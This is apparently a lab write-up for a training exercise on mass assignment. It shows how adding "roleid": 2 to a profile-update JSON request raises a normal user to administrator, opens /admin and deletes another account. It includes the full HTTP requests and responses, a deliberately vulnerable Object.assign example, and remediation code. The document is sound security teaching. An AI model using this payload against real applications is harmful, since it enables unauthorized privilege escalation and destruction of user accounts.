# Lab: User role can be modified in user profile

**Difficulty:** Apprentice  
**Vulnerability:** Mass Assignment  
**OWASP Category:** A01:2021 – Broken Access Control  
**Impact:** Vertical Privilege Escalation  
**Status:** Solved

---

## 1. Vulnerability Overview

This lab contains a **Mass Assignment vulnerability** in the user profile update functionality.

The application allows authenticated users to update their email address through the `/my-account/change-email` endpoint.

However, the backend also accepts a sensitive `roleid` property supplied by the client. By manually adding `"roleid": 2` to the JSON request body, a normal authenticated user can modify their own role from a standard user (`roleid: 1`) to an administrator (`roleid: 2`).

As a result, the user gains access to the administrative panel at `/admin`, which is intended to be accessible only to administrator-level users.

The vulnerability ultimately allows an attacker to perform administrative operations, including deleting other user accounts.

**Root Cause:** The application accepts and processes a sensitive user-controlled property without properly restricting which profile attributes a normal user is authorized to modify.

---

## 2. Source & Sink Identification

### Source

The source is the client-controlled JSON request body submitted to the profile update endpoint.

**Endpoint:**
```http
POST /my-account/change-email
```

**Original request body:**
```json
{
    "email": "wiener@abc"
}
```

The application allows the user to provide an email address. However, additional JSON properties can also be supplied.

### Sink

The sink is the backend operation that updates the user's profile information.

The evidence indicates that the backend accepts the supplied `roleid` property and persists the modified role.

The resulting privilege change affects the authorization decision for the administrative endpoint:

```http
GET /admin
```

This endpoint checks whether the authenticated user has the administrator role.

**Important distinction:** The backend implementation was not directly visible in this lab. The vulnerable property assignment is inferred from the observed request and response behavior.

---

## 3. Vulnerable Code Analysis

The vulnerability occurs because the application accepts a sensitive property from user-controlled input.

A simplified example of a potentially vulnerable implementation would look like:

```javascript
app.post('/my-account/change-email', (req, res) => {

    const user = getCurrentUser(req);

    Object.assign(user, req.body);

    saveUser(user);

    res.redirect('/my-account');

});
```

The important operation is:

```javascript
Object.assign(user, req.body);
```

This operation copies the properties supplied in the request body into the user object.

If the backend does not restrict which properties can be modified, a user may supply properties beyond the intended email field.

For example:

```json
{
    "email": "wiener@abc",
    "roleid": 2
}
```

Instead of modifying only the email address, the application may also modify the user's role.

This is the fundamental problem behind Mass Assignment.

The server should explicitly define which properties a normal user is allowed to modify rather than accepting arbitrary client-supplied properties.

---

## 4. Proof of Concept (PoC)

### Step 1: Authenticate as a Normal User

Log in using the provided credentials:

```text
Username: wiener
Password: peter
```

After authentication, navigate to the My Account page.

### Step 2: Capture the Profile Update Request

Update the email address and intercept the request using Caido or Burp Suite.

The captured request was:

```http
POST /my-account/change-email HTTP/1.1
Host: LAB-ID.web-security-academy.net
Content-Type: text/plain;charset=UTF-8
Cookie: session=<SESSION_COOKIE>

{"email":"wiener@abc"}
```

The server responded with:

```http
HTTP/1.1 302 Found
Location: /my-account
Content-Type: application/json; charset=utf-8
```

Despite returning a redirect status, the response contained a JSON representation of the updated user object:

```json
{
    "username": "wiener",
    "email": "wiener@abc",
    "apikey": "<REDACTED>",
    "roleid": 1
}
```

### Observation

The response revealed an interesting detail:

```json
"roleid": 1
```

The application exposes the user's role identifier in the profile update response.

This provided a useful clue that `roleid` is a property associated with the user's profile object.

At this point, the role had not yet been modified. Further testing was required to determine whether the backend accepted client-controlled changes to this property.

### Step 3: Test for Mass Assignment

Send the original request to Repeater.

Modify the JSON body by adding the `roleid` property:

**Modified request:**

```http
POST /my-account/change-email HTTP/1.1
Host: LAB-ID.web-security-academy.net
Content-Type: text/plain;charset=UTF-8
Cookie: session=<SESSION_COOKIE>

{
    "email": "wiener@abc",
    "roleid": 2
}
```

Send the modified request.

### Step 4: Verify the Role Modification

The server returned:

```http
HTTP/1.1 302 Found
Location: /my-account
Content-Type: application/json; charset=utf-8
```

The JSON response now contained:

```json
{
    "username": "wiener",
    "email": "wiener@abc",
    "apikey": "<REDACTED>",
    "roleid": 2
}
```

**Observation:**

The original role was:

```json
"roleid": 1
```

After submitting the modified request:

```json
"roleid": 2
```

The server accepted the additional property and changed the user's role.

This confirmed the Mass Assignment vulnerability.

### Step 5: Access the Administrative Panel

The lab description indicated that the administrative panel was accessible only to authenticated users with:

```text
roleid = 2
```

Now that the role had been modified, request the administrative endpoint:

```http
GET /admin HTTP/1.1
Host: LAB-ID.web-security-academy.net
Cookie: session=<SESSION_COOKIE>
```

The server returned:

```http
HTTP/1.1 200 OK
Content-Type: text/html; charset=utf-8
```

The response contained the administrative user management interface:

```html
<h1>Users</h1>

<div>
    <span>wiener - </span>
    <a href="/admin/delete?username=wiener">Delete</a>
</div>

<div>
    <span>carlos - </span>
    <a href="/admin/delete?username=carlos">Delete</a>
</div>
```

**Observation:**

The previously inaccessible administrative functionality was now available.

This verified that changing `roleid` resulted in actual vertical privilege escalation, not merely a change in the displayed profile data.

### Step 6: Delete the Target User

The administrative panel exposed a deletion endpoint for each user.

To complete the lab, send:

```http
GET /admin/delete?username=carlos HTTP/1.1
Host: LAB-ID.web-security-academy.net
Cookie: session=<SESSION_COOKIE>
```

The server responded:

```http
HTTP/1.1 302 Found
Location: /admin
```

After following the redirect, the administrative panel returned:

```html
<p>User deleted successfully!</p>
```

The user list no longer contained Carlos.

The lab status changed to:

```text
Congratulations, you solved the lab!
```

**Result: Lab successfully solved.**

---

## 5. Payload Breakdown

The key payload used to exploit the vulnerability was:

```json
{
    "email": "wiener@abc",
    "roleid": 2
}
```

Understanding each property:

| Property | Purpose |
|---|---|
| `email` | Legitimate profile field that the user is allowed to modify. |
| `roleid` | Sensitive property controlling the user's privilege level. |
| `2` | Administrator role identifier specified by the lab. |

The original request contained only the email property.

By adding `roleid` to the JSON body, we tested whether the backend would accept an unauthorized profile attribute.

The application accepted it and changed the user's role.

**Key takeaway:** Mass Assignment does not require injecting code or exploiting a complex parsing weakness. Sometimes, simply supplying an additional property that the backend should not trust is sufficient.

---

## 6. Attack Flow

The complete exploitation chain was:

```text
Authenticate as wiener
        |
        v
Capture profile update request
        |
        v
Observe roleid in the JSON response
        |
        v
Inject "roleid": 2 into the request
        |
        v
Server accepts the additional property
        |
        v
User role changes from 1 to 2
        |
        v
Access /admin successfully
        |
        v
Locate Carlos in the user list
        |
        v
Request /admin/delete?username=carlos
        |
        v
Carlos successfully deleted
        |
        v
Lab Solved
```

---

## 7. Impact

Mass Assignment can lead to serious authorization vulnerabilities when sensitive properties are exposed to client-controlled input.

In this lab, the vulnerability allowed a standard authenticated user to elevate their privileges to administrator level.

### Verified Impact

- Vertical privilege escalation from a normal user to an administrator.
- Unauthorized access to the administrative panel.
- Unauthorized deletion of another user's account.

### Potential Real-World Impact

Depending on the application's functionality and the properties exposed to mass assignment, an attacker might be able to:

- Gain administrative privileges.
- Modify account roles or privilege levels.
- Disable or manipulate other user accounts.
- Access administrative functionality.
- Modify sensitive account settings.
- Potentially compromise application data and other users' accounts.

The actual impact depends on which properties the backend accepts and what functionality becomes accessible after privilege escalation.

---

## 8. Remediation

### 1. Use an Allowlist of Editable Properties

The backend should explicitly define which properties normal users are allowed to modify.

For example:

```javascript
app.post('/my-account/change-email', (req, res) => {

    const user = getCurrentUser(req);

    const allowedUpdates = {
        email: req.body.email
    };

    Object.assign(user, allowedUpdates);

    saveUser(user);

    res.redirect('/my-account');

});
```

This prevents additional client-controlled properties, such as `roleid`, from being assigned.

### 2. Separate Sensitive Account Properties

Properties such as the following should never be modified through an ordinary profile update operation:

```text
roleid
isAdmin
permissions
accountStatus
```

Changes to these properties should use dedicated administrative functionality with strict authorization checks.

### 3. Enforce Server-Side Authorization

Administrative access must be determined using trusted server-side account data.

For example:

```javascript
app.get('/admin', (req, res) => {

    const user = getCurrentUser(req);

    if (user.roleid !== 2) {
        return res.status(403).send('Forbidden');
    }

    res.send('Admin Panel');

});
```

The authorization decision must not rely on a role value supplied by the client.

**Important:** This authorization check alone is not sufficient if another endpoint still allows unauthorized modification of `roleid`. Both property-level access control and endpoint-level authorization must be enforced.

### 4. Validate Input Using Dedicated Schemas

Use request validation schemas or dedicated Data Transfer Objects (DTOs) to ensure that only expected properties are accepted.

Unexpected or unauthorized properties should be rejected or ignored according to a consistent validation policy.

### 5. Test Sensitive Properties During Security Assessments

During an authorized assessment, test whether profile update endpoints accept unexpected properties such as:

```text
role
roleid
isAdmin
admin
permissions
accountType
```

Verify whether any accepted property produces an actual authorization or privilege change.

---

## 9. Key Learning Points

1. **Mass Assignment:** Backend applications can become vulnerable when they automatically assign client-supplied properties to internal objects.

2. **Response Analysis:** The initial JSON response revealed `roleid`, providing a useful clue about the application's internal user properties.

3. **Parameter Injection:** Adding an unexpected property to an otherwise legitimate request can expose unauthorized functionality.

4. **Vertical Privilege Escalation:** Changing `roleid` from `1` to `2` allowed a normal user to obtain administrator-level access.

5. **Authorization Verification:** A modified role value alone is not sufficient evidence of practical privilege escalation. Accessing `/admin` demonstrated the actual security impact.

6. **Real-World Testing:** Profile update endpoints should be tested for unexpected properties, especially properties related to roles, permissions, account status, and administrative privileges.

7. **HTTP Redirect Analysis:** The profile update endpoint returned a `302 Found` response containing a JSON body. Inspecting the response body rather than relying only on the browser's redirect behavior exposed the useful `roleid` value.

---

## 10. Final Conclusion

This lab demonstrated how a Mass Assignment vulnerability can lead to vertical privilege escalation.

The application intended to allow users to update their email addresses. However, it also accepted the sensitive `roleid` property supplied in the request body.

By submitting:

```json
{
    "email": "wiener@abc",
    "roleid": 2
}
```

a normal user successfully changed their own privilege level.

The modified role allowed access to the administrative panel, where the attacker could delete another user's account.

**The fundamental security issue was the application's failure to restrict which user properties could be modified through the profile update endpoint.**
